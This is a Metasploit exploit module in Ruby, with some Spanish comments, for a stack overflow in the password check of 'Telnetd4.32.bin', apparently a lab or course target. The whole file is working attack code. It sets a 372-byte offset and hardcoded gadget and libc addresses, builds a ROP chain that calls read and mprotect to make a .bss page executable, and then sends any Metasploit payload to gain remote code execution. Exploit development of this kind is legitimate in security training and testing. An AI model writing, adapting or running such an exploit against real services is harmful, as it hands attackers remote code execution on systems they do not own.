class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'Telnetd4.32.bin verifyUserPass Buffer Overflow (ret2mprotect)',
      'Description'    => %q{
        Stack buffer overflow in verifyUserPass() (gets, no canary, offset 372).
        NX bypass via ret2libc: mprotect(.bss, RWX) + read_nocancel(0, .bss, len)
        + jump to shellcode. Compatible with arbitrary Metasploit payloads.
      },
      'Author'         => ['SSI18'],
      'License'        => MSF_LICENSE,
      'Platform'       => 'linux',
      'Arch'           => ARCH_X86,
      'Targets'        => [
        ['Linux x86 (static, ret2mprotect)', {
          'Offset'     => 372,
          'Mprotect'   => 0x08073150,   # __mprotect
          'ReadNoCanc' => 0x080726b0,   # __read_nocancel
          'RetGadget'  => 0x08073175,   # ret limpio (compensa vDSO)
          'BssPage'    => 0x0810f000,   # page inside .bss
          'PageLen'    => 0x1000,
        }]
      ],
      'Payload'        => {
        'Space'    => 0x1000 - 1,
        'BadChars' => "\x0a",   # gets() truncates on newline; \x00 is OK
      },
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-12-13'
    ))

    register_options([Opt::RPORT(4218)])
  end

  def exploit
    connect

    payload_len = payload.encoded.length
    if payload_len > target['PageLen']
      fail_with(Failure::BadConfig, "Payload too large (#{payload_len} > #{target['PageLen']})")
    end

    # Cadena ret2libc con compensación de vDSO:
    #   read(0, BssPage, payload_len)  -> ret gadget -> mprotect(BssPage, PageLen, 7)
    #   -> salto a BssPage
    rop = ''
    rop << [target['ReadNoCanc']].pack('V')
    rop << [target['RetGadget']].pack('V')   # compensa desplazamiento de vDSO
    rop << [target['Mprotect']].pack('V')    # retorno falso -> mprotect
    rop << [0].pack('V')                     # fd
    rop << [target['BssPage']].pack('V')     # buf
    rop << [payload_len].pack('V')           # count

    rop << [target['Mprotect']].pack('V')
    rop << [target['BssPage']].pack('V')     # retorno falso -> shellcode
    rop << [target['BssPage']].pack('V')     # addr
    rop << [target['PageLen']].pack('V')     # len
    rop << [7].pack('V')                     # prot

    stage1 = 'A' * target['Offset'] + rop + "\n"
    print_status("Sending stage 1 (#{stage1.length} bytes: padding + ROP + newline)")
    sock.put(stage1)

    print_status("Sending stage 2 (#{payload_len} bytes: payload)")
    sock.put(payload.encoded)

    handler
    disconnect
  end
end